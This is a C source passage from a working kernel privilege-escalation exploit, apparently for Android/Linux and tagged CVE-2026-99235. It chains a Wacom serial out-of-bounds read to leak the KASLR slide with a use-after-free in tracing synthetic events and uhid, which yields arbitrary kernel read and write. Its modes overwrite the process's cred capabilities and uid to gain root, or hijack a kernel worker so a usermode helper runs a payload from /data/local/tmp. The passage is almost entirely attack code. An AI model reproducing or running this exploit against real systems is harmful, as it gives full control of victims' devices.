             ev, (unsigned long long)v0, (unsigned long long)v1, getpid());
    for (size_t i = 0; i < sizeof(g_req); i += 4096)
        g_req[i] = 0;
    for (size_t i = 0; i < glen; i += 4096)
        ((uint8_t *)graph)[i] = 0;
    trunc_wr(TR "/events/kmem/rss_stat/trigger", cmd);
    trunc_wr(TR "/events/power/suspend_resume/trigger", "");
    LOG("[d] armed");
    usleep(2000);

    /* Root cause: the 512B kmemdup must be the very next allocation after
     * the free.  Any syscall in between (open/fork/sleep) allocates from
     * kmalloc-512 and steals the chunk.  So pre-open every fd, delete, then
     * fire CREATE2 with nothing but write() in between. */
    snprintf(cmd, sizeof(cmd), "!%s\n", ev);
    wr_str(TR "/synthetic_events", cmd);
    LOG("[d] freed");
    {
        int cnt = 256;
        const char *e = getenv("SHARK_SPRAY");
        if (e && atoi(e) > 0) cnt = atoi(e);
        spray_prepare(cnt);
        spray_fire(&fake_tp, cnt);
    }
    LOG("[d] sprayed");
    LOG("[d] faulting");
    if (pg != MAP_FAILED) {
        *(volatile uint8_t *)pg = 1;
        munmap(pg, 4096);
    }
    LOG("[d] faulted");
    usleep(30000);
    {
        char hb[256];
        int fd = open(TR "/events/kmem/rss_stat/trigger", O_RDONLY | O_CLOEXEC);
        int n = fd >= 0 ? (int)read(fd, hb, sizeof(hb) - 1) : -1;
        if (fd >= 0) close(fd);
        if (n > 0) { hb[n] = 0; LOG("[d] hitcnt: %s", hb); }
    }
    trunc_wr(TR "/events/kmem/rss_stat/trigger", "");
    wr_str(TR "/tracing_on", "0\n");
    (void)target;
    return 0;
}


/* Read 8 bytes at addr; the copy stops at a NUL byte, so pad with zero. */
/* The synth read copies a NUL-terminated string, so a value containing a
 * 0x00 byte comes back in pieces; stitch them like the reference does. */
static int kread_u64(struct anchor *a, const uint8_t *rg, size_t rlen,
                     uint64_t u, uint64_t addr, uint64_t *out)
{
    uint8_t res[8];
    int off = 0;

    while (off < 8) {
        uint8_t b[16];
        int n = uaf_read(a->fd, rg, rlen, addr + (uint64_t)off, u + 0x800, b, sizeof(b));
        if (n <= 0)
            return -1;
        if (n > 8 - off)
            n = 8 - off;
        memcpy(res + off, b, n);
        off += n;
    }
    memcpy(out, res, 8);
    return 0;
}

static int kread_str(struct anchor *a, const uint8_t *rg, size_t rlen,
                     uint64_t u, uint64_t addr, char *out, size_t cap)
{
    uint8_t b[32];
    int n = uaf_read(a->fd, rg, rlen, addr, u + 0x800, b, sizeof(b));

    if (n <= 0)
        return -1;
    if ((size_t)n >= cap)
        n = (int)cap - 1;
    memcpy(out, b, n);
    out[n] = 0;
    return 0;
}

/* One verified write: trigger, read target-8/target back, retry on miss. */
/* Writer anchor hosts the graph; reader anchor verifies.  They must differ
 * when the written object is the writer's own uhid_device: sending INPUT2 to
 * a device whose worker we just corrupted schedules that worker. */
static int kwrite_verified2(struct anchor *w, struct anchor *r, uint8_t *wg,
                            const uint8_t *rg, size_t rlen,
                            uint64_t uw, uint64_t ur, uint64_t slide,
                            uint64_t target, uint64_t v0, uint64_t v1, int tries)
{
    for (int t = 0; t < tries; t++) {
        uint64_t got = 0;
        size_t wlen = build_write_graph(wg, uw, slide, target, v0, v1);
        if (uaf_write(w->fd, wg, wlen, target, uw + 0x300, v0, v1))
            return -1;
        if (kread_u64(r, rg, rlen, ur, target - 8, &got) == 0 && got == v0) {
            uint64_t b = 0;
            if (kread_u64(r, rg, rlen, ur, target, &b) == 0 &&
                (b & 0xff) == (v1 & 0xff))
                return 0;
        }
        LOG("[d] write miss target=0x%llx try=%d", (unsigned long long)target, t);
    }
    return -1;
}

static int kwrite_verified(struct anchor *a, uint8_t *wg,
                           const uint8_t *rg, size_t rlen, uint64_t u, uint64_t slide,
                           uint64_t target, uint64_t v0, uint64_t v1, int tries)
{
    return kwrite_verified2(a, a, wg, rg, rlen, u, u, slide, target, v0, v1, tries);
}

static void pin_cpu(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    int rc = sched_setaffinity(0, sizeof(set), &set);
    struct sched_param sp;
    memset(&sp, 0, sizeof(sp));
    sp.sched_priority = 20;
    int rc2 = sched_setscheduler(0, SCHED_FIFO, &sp);
    LOG("[t] pin cpu=%d affinity_rc=%d fifo_rc=%d", cpu, rc, rc2);
}

#ifndef CVE99235_ORACLE_LIBRARY
int main(int argc, char **argv)
{
    const char *prof = getenv("SHARK_PROFILE");

    /* Line-buffered writes to a redirected file are lost on a kernel panic;
     * keep stdout unbuffered so every milestone reaches the log. */
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    log_open();
    LOG("[t] ===== run start (pid=%d) =====", getpid());
    alarm(420);   /* hard deadline: a wedged UAF step must not survive */
    if (!prof) {
        fprintf(stderr, "SHARK_PROFILE not set\n");
        return 2;
    }
    if (prof_load(prof)) {
        fprintf(stderr, "profile load failed: %s\n", prof);
        return 2;
    }
    printf("[t] release=%s worker=0x%llx read_base=0x%llx\n",
           g_p.release, (unsigned long long)g_p.worker_link,
           (unsigned long long)g_p.read_base);
    {
        const char *ce = getenv("CC99233_CPU");
        int cpu = ce ? atoi(ce) : -1;
        for (int i = 2; i < argc - 1; i++)
            if (!strcmp(argv[i], "--cpu"))
                cpu = atoi(argv[i + 1]);
        if (cpu >= 0)
            pin_cpu(cpu);
    }
    if (argc > 1 && !strcmp(argv[1], "--xattr")) {
        static uint8_t v[512];
        char out[16];
        int fd = open("/data/local/tmp/w6x", O_CREAT | O_WRONLY, 0644);
        if (fd >= 0) close(fd);
        memset(v, 0x41, sizeof(v));
        errno = 0;
        int r = setxattr("/data/local/tmp/w6x", "user.w6x", v, sizeof(v), 0);
        printf("[t] setxattr rc=%d errno=%d (%s)\n", r, errno, strerror(errno));
        if (r == 0) {
            ssize_t n = getxattr("/data/local/tmp/w6x", "user.w6x", out, sizeof(out));
            printf("[t] getxattr n=%zd first=%02x\n", n, (unsigned char)out[0]);
        }
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--deltest")) {
        int r1, r2;
        errno = 0;
        r1 = wr_str(TR "/synthetic_events", "suspend_resume u64 x\n");
        printf("[t] create rc=%d errno=%d\n", r1, errno);
        usleep(20000);
        errno = 0;
        r2 = wr_append(TR "/synthetic_events", "!suspend_resume\n");
        printf("[t] delete rc=%d errno=%d (%s)\n", r2, errno, strerror(errno));
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--desc")) {
        uint8_t d[1024];
        uint16_t idx[2] = { (uint16_t)g_p.kaslr_idx, (uint16_t)(g_p.kaslr_idx + 1) };
        size_t n = build_anchor_desc(d, idx, 2);
        printf("[t] desc len=%zu\n", n);
        for (size_t i = 0; i < n; i++)
            printf("%02x%s", d[i], (i % 16 == 15) ? "\n" : " ");
        printf("\n");
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--leak")) {
        struct anchor a;
        uint16_t idx[2];
        uint32_t lo, hi;
        uint64_t text;

        idx[0] = (uint16_t)((g_p.kaslr_idx * 4 + g_p.read_base - g_p.read_base) / 4);
        idx[0] = (uint16_t)g_p.kaslr_idx;
        idx[1] = (uint16_t)(idx[0] + 1);
        if (anchor_open(&a, idx, 2)) {
            fprintf(stderr, "anchor open failed\n");
            return 1;
        }
        if (anchor_word(&a, 1, &lo)) { fprintf(stderr, "lo read failed\n"); return 1; }
        anchor_reset(&a);
        if (anchor_word(&a, 2, &hi)) { fprintf(stderr, "hi read failed\n"); return 1; }
        text = ((uint64_t)hi << 32) | lo;
        printf("[t] worker.func=0x%016llx slide=0x%llx\n",
               (unsigned long long)text, (unsigned long long)(text - g_p.worker_link));
        close(a.evfd);
        close(a.fd);
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--cred")) {
        struct anchor a;
        uint16_t idx[4] = { 1096, 1097, (uint16_t)g_p.kaslr_idx,
                            (uint16_t)(g_p.kaslr_idx + 1) };
        uint32_t lo, hi, qlo, qhi;
        uint64_t text, slide, self, u, head, link, task = 0, real_cred = 0, cred = 0;
        static uint8_t wg[4096], rg[4096];
        size_t rlen;
        char comm[32];
        cpu_set_t cs;

        CPU_ZERO(&cs);
        CPU_SET(4, &cs);
        sched_setaffinity(0, sizeof(cs), &cs);
        if (anchor_open(&a, idx, 4)) { fprintf(stderr, "anchor open failed\n"); return 1; }
        if (anchor_word(&a, 1, &qlo) || (anchor_reset(&a), anchor_word(&a, 2, &qhi))) {
            fprintf(stderr, "waitq read failed\n"); return 1; }
        self = ((uint64_t)qhi << 32) | qlo;
        if (anchor_reset(&a), anchor_word(&a, 3, &lo) ||
            (anchor_reset(&a), anchor_word(&a, 4, &hi))) {
            fprintf(stderr, "worker read failed\n"); return 1; }
        text = ((uint64_t)hi << 32) | lo;
        slide = text - g_p.worker_link;
        u = self - g_p.waitq_self;
        printf("[t] slide=0x%llx uhid=0x%llx\n",
               (unsigned long long)slide, (unsigned long long)u);
        rlen = build_read_graph(rg, u, slide);

        head = g_p.init_task + slide + g_p.ts_tasks;
        if (kread_u64(&a, rg, rlen, u, head + 8, &link)) {
            fprintf(stderr, "task head read failed\n"); return 1; }
        for (int d = 0; d < 256; d++) {
            uint64_t pid = 0;
            if (!link || link == head || (link >> 48) != 0xffff)
                break;
            task = link - g_p.ts_tasks;
            if (kread_str(&a, rg, rlen, u, task + g_p.ts_comm, comm, sizeof(comm)) == 0 &&
                !strncmp(comm, "W61821T", 7)) {
                if (kread_u64(&a, rg, rlen, u, task + g_p.ts_real_cred, &real_cred) ||
                    kread_u64(&a, rg, rlen, u, task + g_p.ts_cred, &cred)) {
                    fprintf(stderr, "cred read failed\n"); return 1; }
                break;
            }
            if (kread_u64(&a, rg, rlen, u, link + 8, &link))
                break;
        }
        if (!task || !cred) { fprintf(stderr, "task not found\n"); return 1; }
        printf("[t] task=0x%llx comm=%s real_cred=0x%llx cred=0x%llx\n",
               (unsigned long long)task, comm,
               (unsigned long long)real_cred, (unsigned long long)cred);

        {
            uint64_t full = 0x1ffffffffffULL;
            struct { uint64_t off, v0, v1; const char *n; } plan[] = {
                { 72 + 8, full, full & 0xff, "bset+8" },
                { 72,     full, full & 0xff, "bset"   },
                { 64,     full, full & 0xff, "eff"    },
                { 56,     0,    full & 0xff, "perm"   },
                { 56 - 8, 0,    0,           "perm-8" },
            };
            for (unsigned i = 0; i < sizeof(plan) / sizeof(plan[0]); i++) {
                uint64_t tgt = cred + plan[i].off;
                int rc = kwrite_verified(&a, wg, rg, rlen, u, slide,
                                         tgt, plan[i].v0, plan[i].v1, 6);
                printf("[t] cred %-7s @0x%llx rc=%d\n", plan[i].n,
                       (unsigned long long)tgt, rc);
            }
        }
        if (setgid(0) || setuid(0))
            printf("[t] setuid/setgid errno=%d\n", errno);
        printf("[t] uid=%d euid=%d\n", getuid(), geteuid());
        return getuid() == 0 ? 0 : 1;
    }
    if (argc > 1 && !strcmp(argv[1], "--umh")) {
        struct anchor a, b;
        uint16_t idx[4] = { 1096, 1097, (uint16_t)g_p.kaslr_idx,
                            (uint16_t)(g_p.kaslr_idx + 1) };
        uint32_t lo, hi, qlo, qhi;
        uint64_t text, slide, self, u, ub;
        static uint8_t wg[4096], rg[4096];
        size_t rlen;
        cpu_set_t cs;

        CPU_ZERO(&cs); CPU_SET(4, &cs); sched_setaffinity(0, sizeof(cs), &cs);
        LOG("[t] --- umh stage, opening anchors ---");
        if (anchor_open(&a, idx, 4)) { LOG("[t] A open failed"); return 1; }
        if (anchor_word(&a, 1, &qlo) || (anchor_reset(&a), anchor_word(&a, 2, &qhi))) {
            LOG("[t] A waitq failed"); return 1; }
        self = ((uint64_t)qhi << 32) | qlo;
        if (anchor_reset(&a), anchor_word(&a, 3, &lo) ||
            (anchor_reset(&a), anchor_word(&a, 4, &hi))) {
            LOG("[t] A worker failed"); return 1; }
        text = ((uint64_t)hi << 32) | lo;
        slide = text - g_p.worker_link;
        u = self - g_p.waitq_self;
        LOG("[t] A slide=0x%llx uhid=0x%llx", (unsigned long long)slide,
            (unsigned long long)u);
        /* B hosts the UMH subprocess_info; reads keep going through A. */
        if (anchor_open(&b, idx, 4)) { LOG("[t] B open failed"); return 1; }
        if (anchor_word(&b, 1, &qlo) || (anchor_reset(&b), anchor_word(&b, 2, &qhi))) {
            LOG("[t] B waitq failed"); return 1; }
        ub = (((uint64_t)qhi << 32) | qlo) - g_p.waitq_self;
        if ((ub >> 48) != 0xffff || (ub & 0x3fff)) { LOG("[t] B base invalid"); return 1; }
        LOG("[t] B uhid=0x%llx", (unsigned long long)ub);
        rlen = build_read_graph(rg, u, slide);

        {
            const char *pay = "/data/local/tmp/w61821t-payload";
            uint64_t path_s = ub + 0x2500, argv_a = ub + 0x2600, envp_a = ub + 0x2680;
            uint64_t umh = 0xffffffc0804ddaecULL + slide;
            struct { uint64_t t, v0, v1; const char *n; } plan[32];
            int np = 0;
            size_t plen = strlen(pay) + 1;

            for (int off = (int)((plen + 8) / 9) * 9 - 9; off >= 0; off -= 9) {
                uint64_t v0 = 0, v1 = 0;
                for (int k = 0; k < 8; k++)
                    if ((size_t)(off + k) < plen)
                        v0 |= (uint64_t)(uint8_t)pay[off + k] << (8 * k);
                if ((size_t)(off + 8) < plen)
                    v1 = (uint8_t)pay[off + 8];
                plan[np++] = (typeof(plan[0])){ path_s + (uint64_t)off + 8, v0, v1, "path" };
            }
            plan[np++] = (typeof(plan[0])){ envp_a + 8, 0, 0, "envp0" };
            plan[np++] = (typeof(plan[0])){ argv_a + 16, 0, 0, "argv1" };
            plan[np++] = (typeof(plan[0])){ argv_a + 8, path_s, 0, "argv0" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2450, 0, 0, "si.data" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2448, 0, 0, "si.cleanup" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2440, 0, 0, "si.init" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2438, 0, 0, "si.wait" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2430, envp_a, 0, "si.envp" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2428, argv_a, 0, "si.argv" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2420, path_s, 0, "si.path" };
            plan[np++] = (typeof(plan[0])){ ub + 0x2418, 0, 0, "si.complete" };

            for (int i = 0; i < np; i++) {
                LOG("[t] umh -> %s @u+0x%llx", plan[i].n,
                    (unsigned long long)(plan[i].t - ub));
                int rc = kwrite_verified2(&b, &a, wg, rg, rlen, ub, u, slide,
                                          plan[i].t, plan[i].v0, plan[i].v1, 3);
                LOG("[t] umh %-11s rc=%d", plan[i].n, rc);
                if (rc) { LOG("[t] abort at %s", plan[i].n); return 1; }
            }
            LOG("[t] sub_info fields verified; writing work fields");
            /* work/sub_info share the struct: func last-but-one, hid is the
             * final write so nothing sends INPUT2 to B after the worker is
             * corrupted. */
            {
                uint64_t wf[4][3] = {
                    { ub + 0x2410, umh, 0 },
                    { ub + 0x2408, ub + 0x23f8, umh & 0xff },
                    { ub + 0x2400, ub + 0x23f8, 0xf8 },
                    { ub + 0x23f8, 0, 0xf8 },
                };
                const char *wn[4] = { "work.func", "entry.prev", "entry.next", "work.data" };
                for (int i = 0; i < 4; i++) {
                    LOG("[t] umh -> %s", wn[i]);
                    int rc = kwrite_verified2(&b, &a, wg, rg, rlen, ub, u, slide,
                                              wf[i][0], wf[i][1], wf[i][2], 3);
                    LOG("[t] umh %-11s rc=%d", wn[i], rc);
                    if (rc) { LOG("[t] abort at %s", wn[i]); return 1; }
                }
            }
            if (getenv("SHARK_TRIGGER")) {
                LOG("[t] writing hid=0 (last INPUT2 to B)");
                int rc = kwrite_verified2(&b, &a, wg, rg, rlen, ub, u, slide,
                                          ub + 0x48, 0, 0, 3);
                LOG("[t] hid rc=%d", rc);
                if (rc) return 1;
                LOG("[t] CREATE2 trigger");
                {
                    uint8_t c[4096];
                    memset(c, 0, sizeof(c));
                    memcpy(c, "trig", 4);
                    memcpy(c + 192, "trig", 4);
                    memcpy(c + 256, &(uint16_t){ 8 }, 2);
                    memcpy(c + 258, &(uint16_t){ 0x03 }, 2);
                    memcpy(c + 260, &(uint32_t){ 0xffff }, 4);
                    memcpy(c + 264, &(uint32_t){ 0x9933 }, 4);
                    memset(c + 276, 0, 8);
                    int r = uhid_send(b.fd, UHID_CREATE2, c, 284);
                    LOG("[t] CREATE2 rc=%d errno=%d", r, errno);
                }
                sleep(2);
                LOG("[t] proof: see /data/local/tmp/w61821t-proof");
            }
            LOG("[t] done");
        }
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--cred1")) {
        struct anchor a;
        uint16_t idx[4] = { 1096, 1097, (uint16_t)g_p.kaslr_idx,
                            (uint16_t)(g_p.kaslr_idx + 1) };
        uint32_t lo, hi, qlo, qhi;
        uint64_t text, slide, self, u, head, link, task = 0, real_cred = 0, cred = 0;
        static uint8_t wg[4096], rg[4096];
        size_t rlen;
        char comm[32] = {0};
        cpu_set_t cs;

        CPU_ZERO(&cs); CPU_SET(4, &cs); sched_setaffinity(0, sizeof(cs), &cs);
        if (anchor_open(&a, idx, 4)) { printf("[t] anchor open failed\n"); return 1; }
        if (anchor_word(&a, 1, &qlo) || (anchor_reset(&a), anchor_word(&a, 2, &qhi))) {
            printf("[t] waitq failed\n"); return 1; }
        self = ((uint64_t)qhi << 32) | qlo;
        if (anchor_reset(&a), anchor_word(&a, 3, &lo) ||
            (anchor_reset(&a), anchor_word(&a, 4, &hi))) {
            printf("[t] worker failed\n"); return 1; }
        text = ((uint64_t)hi << 32) | lo;
        slide = text - g_p.worker_link;
        u = self - g_p.waitq_self;
        printf("[t] slide=0x%llx uhid=0x%llx\n",
               (unsigned long long)slide, (unsigned long long)u);
        rlen = build_read_graph(rg, u, slide);
        head = g_p.init_task + slide + g_p.ts_tasks;
        if (kread_u64(&a, rg, rlen, u, head + 8, &link)) {
            printf("[t] head read failed\n"); return 1; }
        for (int d = 0; d < 256; d++) {
            if (!link || link == head || (link >> 48) != 0xffff) break;
            task = link - g_p.ts_tasks;
            if (kread_str(&a, rg, rlen, u, task + g_p.ts_comm, comm, sizeof(comm)) == 0 &&
                !strncmp(comm, "W61821T", 7)) {
                if (kread_u64(&a, rg, rlen, u, task + g_p.ts_real_cred, &real_cred)) real_cred = 0;
                if (kread_u64(&a, rg, rlen, u, task + g_p.ts_cred, &cred)) cred = 0;
                break;
            }
            if (kread_u64(&a, rg, rlen, u, link + 8, &link)) break;
        }
        printf("[t] task=0x%llx comm=%s real=0x%llx cred=0x%llx\n",
               (unsigned long long)task, comm,
               (unsigned long long)real_cred, (unsigned long long)cred);
        if (!task || !cred) { printf("[t] task not found\n"); return 1; }
        {
            uint64_t full = 0x1ffffffffffULL;
            uint64_t tgt = cred + 80;   /* bset+8: field0 lands on cap_bset */
            int rc = kwrite_verified(&a, wg, rg, rlen, u, slide, tgt, full, full & 0xff, 6);
            uint64_t got = 0;
            printf("[t] write bset+8 @0x%llx rc=%d\n", (unsigned long long)tgt, rc);
            if (kread_u64(&a, rg, rlen, u, cred + 72, &got) == 0)
                printf("[t] readback cap_bset=0x%llx\n", (unsigned long long)got);
        }
        printf("[t] survived, uid=%d euid=%d\n", getuid(), geteuid());
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "--wtest")) {
        struct anchor a;
        uint16_t idx[4] = { 1096, 1097, (uint16_t)g_p.kaslr_idx,
                            (uint16_t)(g_p.kaslr_idx + 1) };
        uint32_t lo, hi, qlo, qhi;
        uint64_t text, slide, self, u, tgt;
        static uint8_t wg[4096], rg[4096];
        uint8_t out[64];
        size_t wlen, rlen;
        uint64_t v0 = 0x4142434445464748ULL, v1 = 0x5a;

        if (anchor_open(&a, idx, 4)) {
            fprintf(stderr, "anchor open failed\n");
            return 1;
        }
        if (anchor_word(&a, 1, &qlo) || (anchor_reset(&a), anchor_word(&a, 2, &qhi))) {
            fprintf(stderr, "waitq read failed\n");
            return 1;
        }
        self = ((uint64_t)qhi << 32) | qlo;
        if (anchor_reset(&a), anchor_word(&a, 3, &lo) ||
            (anchor_reset(&a), anchor_word(&a, 4, &hi))) {
            fprintf(stderr, "worker read failed\n");
            return 1;
        }
        text = ((uint64_t)hi << 32) | lo;
        slide = text - g_p.worker_link;
        u = self - g_p.waitq_self;
        if ((self >> 48) != 0xffff || (slide & 0x1fffff) || (u & 0x3fff)) {
            fprintf(stderr, "leak validation failed\n");
            return 1;
        }
        tgt = u + 0x2380;
        LOG("[t] wtest leak ok slide=0x%llx uhid=0x%llx", (unsigned long long)slide,
            (unsigned long long)u);
        printf("[t] slide=0x%llx uhid=0x%llx target=0x%llx v0=0x%llx v1=0x%llx\n",
               (unsigned long long)slide, (unsigned long long)u,
               (unsigned long long)tgt, (unsigned long long)v0,
               (unsigned long long)v1);
        LOG("[t] wtest arming");
        wlen = build_write_graph(wg, u, slide, tgt, v0, v1);
        if (uaf_write(a.fd, wg, wlen, tgt, u + 0x300, v0, v1)) {
            fprintf(stderr, "write trigger failed\n");
            return 1;
        }
        rlen = build_read_graph(rg, u, slide);
        for (int k = 0; k < 2; k++) {
            uint64_t addr = tgt - 8 + (uint64_t)k * 8;
            int n = uaf_read(a.fd, rg, rlen, addr, u + 0x800, out, sizeof(out));
            if (n < 0) {
                printf("[t] verify @0x%llx failed\n", (unsigned long long)addr);
                continue;
            }
            printf("[t] verify @0x%llx:", (unsigned long long)addr);
            for (int i = 0; i < n; i++)
                printf(" %02x", out[i]);
            printf("\n");
        }
        return 0;
    }
    if (argc > 2 && !strcmp(argv[1], "--read")) {
        struct anchor a;
        uint16_t idx[4] = { 1096, 1097, (uint16_t)g_p.kaslr_idx,
                            (uint16_t)(g_p.kaslr_idx + 1) };
        uint32_t lo, hi, qlo, qhi;
        uint64_t text, slide, self, u, tgt;
        static uint8_t graph[4096];
        uint8_t out[256];
        size_t glen;
        int n;

        /* One anchor carries both the waitq self pointer (rid 1/2) and
         * worker.func (rid 3/4): the graph must land in THIS object. */
        if (anchor_open(&a, idx, 4)) {
            fprintf(stderr, "anchor open failed\n");
            return 1;
        }
        if (anchor_word(&a, 1, &qlo) || (anchor_reset(&a), anchor_word(&a, 2, &qhi))) {
            fprintf(stderr, "waitq read failed\n");
            return 1;
        }
        self = ((uint64_t)qhi << 32) | qlo;
        if (anchor_reset(&a), anchor_word(&a, 3, &lo) ||
            (anchor_reset(&a), anchor_word(&a, 4, &hi))) {
            fprintf(stderr, "worker read failed\n");
            return 1;
        }
        text = ((uint64_t)hi << 32) | lo;
        slide = text - g_p.worker_link;
        u = self - g_p.waitq_self;
        if ((self >> 48) != 0xffff || (slide & 0x1fffff) || (u & 0x3fff)) {
            fprintf(stderr, "leak validation failed self=0x%llx text=0x%llx\n",
                    (unsigned long long)self, (unsigned long long)text);
            return 1;
        }
        printf("[t] slide=0x%llx uhid=0x%llx target=%s\n",
               (unsigned long long)slide, (unsigned long long)u, argv[2]);
        glen = build_read_graph(graph, u, slide);
        tgt = !strcmp(argv[2], "worker") ? u + 0x2408
            : !strcmp(argv[2], "waitq") ? u + 0x1170
            : strtoull(argv[2], 0, 0);
        n = uaf_read(a.fd, graph, glen, tgt, u + 0x800, out, sizeof(out));
        if (n < 0) {
            printf("[t] read failed\n");
            return 1;
        }
        printf("[t] read %d bytes:", n);
        for (int i = 0; i < n; i++)
            printf(" %02x", out[i]);
        printf("\n");
        return 0;
    }
    printf("[t] usage: --leak | --read <hexaddr>\n");
    return 0;
}

#endif /* CVE99235_ORACLE_LIBRARY */

/* In-process native entry point used by the CVE-2026-99235 backend.
 * It exercises only the Wacom serial OOB read leak (no profile file, no
 * external executable) and returns 0 with the derived KASLR slide. */
int cve99235_oracle_leak(uint64_t kaslr_idx, uint64_t worker_link, uint64_t *slide_out)
{
    struct anchor a;
    uint16_t idx[2];
    uint32_t lo = 0, hi = 0;
    int rc = 0;

    if (!slide_out || !kaslr_idx || !worker_link || kaslr_idx > 0xfffe)
        return -1;
    idx[0] = (uint16_t)kaslr_idx;
    idx[1] = (uint16_t)(kaslr_idx + 1);
    if (anchor_open(&a, idx, 2))
        return -2;
    if (anchor_word(&a, 1, &lo))
        rc = -3;
    anchor_reset(&a);
    if (!rc && anchor_word(&a, 2, &hi))
        rc = -4;
    for (int i = 0; i < a.nev; i++)
        close(a.evfds[i]);
    close(a.fd);
    if (rc)
        return rc;
    {
        uint64_t text = ((uint64_t)hi << 32) | lo;
        uint64_t slide = text - worker_link;
        if ((slide & 0x1fffffULL) != 0)
            return -5;
        *slide_out = slide;
    }
    return 0;
}
